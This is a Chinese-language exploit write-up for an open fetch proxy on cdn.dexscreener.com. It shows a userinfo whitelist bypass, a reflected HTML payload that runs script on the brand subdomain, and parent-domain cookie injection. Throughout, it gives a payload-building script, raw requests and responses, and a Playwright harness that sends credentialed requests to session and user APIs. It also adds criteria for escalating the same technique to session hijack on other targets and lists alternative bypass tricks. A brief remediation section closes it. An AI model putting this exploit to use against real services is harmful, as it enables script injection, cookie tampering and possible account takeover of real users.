# cdn.<brand>.com/fetch 上游 body + content-type 原样透传 → 品牌子域 origin 内联脚本执行

## 0. 一句话

`GET https://cdn.dexscreener.com/fetch?src=<上游 URL>` 是"任意 HTTPS 取回代理"，白名单可用 **URL userinfo** 绕过
（`src=https://dd.dexscreener.com@<真实主机>/<path>`：校验方看到 `dexscreener.com`，实际连接 `@` 后面的主机）。
它把上游响应的 **content-type 与 body 原样**回给浏览器，且**不追加** `Content-Security-Policy` /
`Content-Disposition` / `X-Content-Type-Options` / sandbox。

因此任何能返回 `text/html` 的上游（连现成的"响应头回显"端点都够）都会让其中的 `<script>` 在
**`cdn.dexscreener.com` 这个品牌子域 origin** 下真实执行 —— 可写 `Domain=.dexscreener.com` 的父域 Cookie、
可发同站带凭据请求。

> 与同入口另两条的分工（同一 `/fetch?src=`，不同利用面，别写重复）：
> - 响应头面（任意 `Set-Cookie` / CORS 反射 / Cookie Bomb）：`dexscreener-cdn-fetch-response-header-reflection-set-cookie`
> - 跳转面（`Refresh` 头 + meta refresh）：`dexscreener-cdn-fetch-refresh-header-open-redirect`
> - 本条：**响应体 + content-type** 透传 → 子域 origin 脚本执行 + 父域客户端 Cookie 注入

## 1. 前置条件

1. `/fetch?src=` 型取回代理，且白名单是**子串/后缀**匹配（`@` 前放品牌域有效）。若按解析后的 host 校验，userinfo 无效，本招不成立。
2. 一个能返回 `text/html` 的上游。最省事：`https://postman-echo.com/response-headers?Content-Type=text/html&x=<script>…</script>`
   —— 它把 `x` 的值原样回显到 JSON 体里，同时把响应 `content-type` 设成 `text/html`。**JSON 体里的引号和花括号只是文本节点，`<script>` 照样被 HTML 解析器执行**。
   也可用 `httpbin.org/html`（纯静态、无脚本，只能证明渲染不能证明执行）、自建 VPS、目标站自身可上传的 HTML/SVG。
3. 受害者必须**顶层导航**打开 `cdn.dexscreener.com/fetch?...` 链接（真实点击/`page.goto`）。
   `<img src=>`、`<iframe>`、跨源 `fetch` 触发时，Chrome 的三方 Cookie/内容策略会让结论失真。
4. 走平台记录代理时注意它会剥离/改写部分响应头，容易造成假阴性；浏览器侧开 `ignore_https_errors`。

## 2. 拼 URL（双层编码，别手写）

```python
# build.py
import urllib.parse

payload = ("<script>window.ZQ={o:location.origin};"
           "document.title='ZQ3186B '.concat(location.origin);"
           "document.cookie='zq3186=1;Domain=.dexscreener.com;Path=/';</script>")

inner = ("https://postman-echo.com/response-headers?Content-Type=text/html&x="
         + urllib.parse.quote(payload, safe=""))

# userinfo 绕过：白名单里出现 dd.dexscreener.com，实际连 postman-echo.com
src = "https://dd.dexscreener.com@" + inner.split("://", 1)[1]

print("https://cdn.dexscreener.com/fetch?src=" + urllib.parse.quote(src, safe=""))
```

## 3. 入口请求（curl，第一层判据）

```
GET /fetch?src=https%3A%2F%2Fdd.dexscreener.com%40postman-echo.com%2Fresponse-headers%3FContent-Type%3Dtext%2Fhtml%26x%3D%3Cscript%3E...%3C%2Fscript%3E HTTP/2
Host: cdn.dexscreener.com
User-Agent: <浏览器或任意 UA>
```

实测响应：

```
HTTP/2 200
content-type: text/html; charset=utf-8
content-length: 809
cache-control: public, max-age=15552000
cf-cache-status: DYNAMIC
(没有 content-security-policy / content-disposition / x-content-type-options / x-frame-options)

{"Content-Type":"text/html","x":"<script>window.ZQ={o:location.origin};…</script>"}
```

判据：
- `HTTP/2 200` 且 `content-type` = 上游声明的 `text/html`（不是 `application/json`/`text/plain`）；
- 正文里能看见自己写的那段 `<script>` **逐字**；
- 头里 **没有** `Content-Disposition`（否则会变成下载）、**没有** `CSP`/`X-Content-Type-Options`（否则脚本会被拦）；
- `cf-cache-status: DYNAMIC` —— 上游带 `Set-Cookie`（本例 `sails.sid`）使 CF 不缓存，所以这条只能**实时代理**，不是缓存投毒（连发三次均 DYNAMIC）。

## 4. 浏览器层（决定性：脚本是否真在品牌子域 origin 跑）

```python
from playwright.sync_api import sync_playwright
import sys
URL = sys.argv[1]

with sync_playwright() as p:
    b = p.chromium.launch(headless=True)
    ctx = b.new_context(ignore_https_errors=True)
    pg = ctx.new_page()
    pg.on("console", lambda m: print("CONSOLE:", m.text))
    pg.on("request", lambda r: print("REQ:", r.url, (r.headers or {}).get("cookie")))

    pg.goto(URL, wait_until="domcontentloaded")          # 必须顶层导航
    print(pg.evaluate(
        "({origin:location.origin, ct:document.contentType, title:document.title,"
        "  cookie:document.cookie, ZQ:window.ZQ})"))

    # 客户端 cookie 注入到父域
    print(pg.evaluate("document.cookie='zq3186=1;Domain=.dexscreener.com;Path=/'"))
    print("after write:", pg.evaluate("document.cookie"))

    # 同站带凭据请求（看能否读到会话数据）
    print(pg.evaluate("""
      Promise.allSettled([
        fetch('https://cms.dexscreener.com/api/auth/session',{credentials:'include'}).then(r=>r.text()),
        fetch('https://cms.dexscreener.com/api/users',{credentials:'include'}).then(r=>r.text())
      ]).then(rs=>rs.map(r=>r.status+':'+(r.value||r.reason)))
    """))
    b.close()
```

实测回读：

```
document.origin      = "https://cdn.dexscreener.com"
document.contentType = "text/html"
document.title       = "ZQ3186B https://cdn.dexscreener.com"
window.ZQ            = {o:"https://cdn.dexscreener.com", ...}
document.cookie      = ""  →  写后 "zq3186=1"
```

判据：`location.origin` 是**品牌子域**（不是 postman-echo）、`contentType=text/html`、`title` 被脚本改写、标记变量存在。
只有这几条同时成立才算"脚本执行"；光看到响应体里有 `<script>` 不算。

## 5. 父域 Cookie 注入（真实生效的那一半）

页面上下文执行：

```js
document.cookie = 'zq3186=1; Domain=.dexscreener.com; Path=/';
```

随后导航 `https://dexscreener.com/`，实际请求头：

```
Cookie: zq3186=1
```

判据：**看导航 apex 的请求头**，不是只看 `document.cookie`。该 origin 上原本可读的非 HttpOnly cookie 只有空的（`DS-Country`/`__cf_ob` 是 apex host-only 不发给 cdn，`__cf_bm` 是 HttpOnly），所以这是纯粹的客户端侧注入，不需要服务端 `Set-Cookie` 面（那条在响应头条目里）。

## 6. 同站带凭据请求 —— 边界（必须写明，别升级成会话劫持）

页面内 `credentials:'include'` 请求确实发出并带上 Cookie：

```
REQ https://cms.dexscreener.com/api/auth/session   Cookie: zq3186=1
REQ https://cms.dexscreener.com/api/users          Cookie: zq3186=1; authjs.csrf-token=…; authjs.callback-url=…; __cflb=…
REQ https://api.dexscreener.com/latest/dex/search  Cookie: …
```

但：

- `cms.dexscreener.com` **不返回 ACAO** → fetch 全部 `TypeError`，console 明确
  `blocked by CORS policy: No 'Access-Control-Allow-Origin' header is present`；
- `curl -H 'Origin: https://cdn.dexscreener.com'` 复核：`/api/auth/session` → `200 "null"`、`/api/users` → `401` 空体、`/api/auth/csrf` → 200 但同样无 ACAO；
- `api.dexscreener.com` 虽回 `ACAO:*`，但 `credentials:'include'` 被浏览器拒（通配符 + 凭据不合法），只能读公开行情数据。

结论：**本条是"品牌子域任意脚本执行 + 父域 cookie 注入"，不是会话劫持 / 账户接管。**
该 origin 没有非 HttpOnly 的会话凭据可读，HttpOnly 的 `authjs.*` 也取不到值（CORS 挡住响应）。

## 7. 什么时候这条能升级成会话劫持

打别家时按同一流程验，若满足任一条即可升级：

1. 目标把**会话标识放在非 HttpOnly cookie**（JSON 化 session、`JSESSIONID` 类无签名值）→ `document.cookie` 直接读走；
2. 被注入的域 origin 上有 **同源可读** 的身份接口（本站自有 API 且同源，无 CORS 问题）→ `fetch` 直接拿数据；
3. 父域 cookie 被应用信任（例如 `role=`、`uid=` 明文 cookie、或 CSRF token 未绑定）→ 配合写接口做越权。
本目标三条均不成立。

## 8. 缓存 / 稳定性观察

- 同一 payload URL 连发三次均 `cf-cache-status: DYNAMIC`（上游 `Set-Cookie: sails.sid` 阻止 CF 边缘缓存）；
- 对照实验：`httpbin.org/html?zqr=<random>` 首请求 `MISS`、2s 后 `HIT(age=3/10)`，浏览器打开 HIT 响应正常渲染（`h1="Herman Melville - Moby-Dick"`，4317B）——说明"可缓存"通道存在，但该静态源没有可控脚本。**想稳定复现就别指望缓存，直接实时代理。**

## 9. 常见失败原因

| 现象 | 原因 |
|---|---|
| 响应 200 但浏览器显示一堆带引号的 JSON 文本 | 上游没把 `Content-Type` 设成 `text/html`，浏览器按纯文本解析 |
| 变成"下载文件" | 上游/代理带了 `Content-Disposition: attachment` |
| body 里有 `<script>` 但没执行 | 有 CSP 或 `X-Content-Type-Options: nosniff` 生效，或不是顶层导航 |
| `location.origin` 是上游站点 | 你直接开了上游 URL，没走 `/fetch?src=`；或代理 302 出去了 |
| 白名单拒绝（403/400） | userinfo 无效（白名单按解析后 host 校验），换 `#`/`?`/路径穿越/开放重定向跟随等原语 |
| `document.cookie` 写了但 apex 不带 | Cookie 写在 cdn host-only（漏 `Domain=.dexscreener.com`），或 Chrome 三方策略拦了非顶层导航场景 |
| fetch 全 `TypeError` | 正常：`cms` 无 ACAO，这就是本条的阴性边界，不要当成"被 WAF 拦" |
| 拿 403/挑战页当异常 | CF 前置域基线本就可能是 403 挑战页，先取基线再对比 |

## 10. 修复要点（防守方）

1. 代理**不要透传上游 content-type**：统一 `Content-Type: application/octet-stream` + `Content-Disposition: attachment` + `X-Content-Type-Options: nosniff`；
2. 在 `/fetch` 响应上强制 `Content-Security-Policy: default-src 'none'; sandbox`；
3. 白名单按**解析后的 host** 精确校验，不要只看字符串（userinfo 绕过）；
4. 用户/第三方内容放到**独立 registrable domain**，与该 Cookie 域隔离。